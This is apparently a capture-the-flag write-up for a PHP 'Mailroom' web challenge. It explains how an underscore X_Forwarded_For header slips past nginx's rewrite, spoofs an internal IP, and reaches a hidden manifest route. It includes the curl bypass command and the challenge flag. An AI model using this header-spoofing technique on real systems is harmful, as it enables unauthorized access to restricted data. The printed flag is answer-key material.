# Mailroom

**Category:** Web · **Points:** 100 · **Author:** Abo-Mhmd · Easy

A small PHP mailroom tracker with an internal manifest route. The public tracker hides parcel contents, the manifest shows them, and the IP gate trusts a forwarded header. nginx rewrites `X-Forwarded-For`, but PHP folds `X_Forwarded_For` into the same server key, which gets past the gate.

## Challenge

> Substation 7 has a small mailroom node that the 0600 desk uses to track parcels. It has been up for years and nobody has looked at it in a while.
>
> The public tracker shows codes, senders and statuses. It does not show what is inside anything.
>
> Select Start Instance, then Open Instance URL. Submit the full flag from your team's current instance. Resetting the instance invalidates its previous flag. Enjoy

![the Mailroom challenge dialog](assets/mailroom/00-challenge.png)

## The node

The homepage is a tracking form that posts to `/track?code=...`. The source has one comment:

```html
<!-- nginx terminates TLS in front of this node and sets X-Forwarded-For for us.
     TODO: the internal gate should not trust that header, it is on the list. -->
```

`robots.txt` adds two paths:

```
User-agent: *
Disallow: /internal/
Disallow: /admin
```

`/admin` is a dead end with a redacted flag. `/track?code=S7-9004-01` shows the parcel sender, recipient and status, plus the line `Contents are not shown on the public tracker.`

Fuzzing `/internal/` with a common wordlist finds `/internal/manifest`. Without the right IP it returns:

```
403 -- the manifest is internal only.
This route is meant for the 0600 desk on 10.7.0.0/24. You look like 127.0.0.1.
```

## The header bypass

Sending `X-Forwarded-For: 10.7.0.5` does not change the result. nginx overwrites that header before PHP sees it, so the gate still sees `127.0.0.1`.

PHP builds `$_SERVER['HTTP_X_FORWARDED_FOR']` from the request header name by turning dashes into underscores. An underscore header such as `X_Forwarded_For` therefore lands on the same key. nginx only rewrites the dashed header, so the underscore version survives:

```bash
curl -s -H 'X_Forwarded_For: 10.7.0.5' \
  'https://6f5490617e7265635e8b3a63618c2fae.web.voidteamjo.com/internal/manifest'
```

![dashed X-Forwarded-For is overwritten, underscore X_Forwarded_For reaches the gate](assets/mailroom/01-bypass.png)

## The manifest

The manifest returns six parcels. The last row is the one that matters:

| code | sender | recipient | status | contents |
| --- | --- | --- | --- | --- |
| S7-9004-01 | 0xvoid | 0xvoid | held at desk | `0xV01D{cc824062cae1acd1244480486291ef505a0064f5868111e4}` |

The other five rows are ordinary mailroom items (fuses, a rectifier, filters, a keycard reader). Only the `0xvoid` parcel carries the flag.

![extracting the flag from the internal manifest](assets/mailroom/02-manifest.png)

## Flag

```
0xV01D{cc824062cae1acd1244480486291ef505a0064f5868111e4}
```
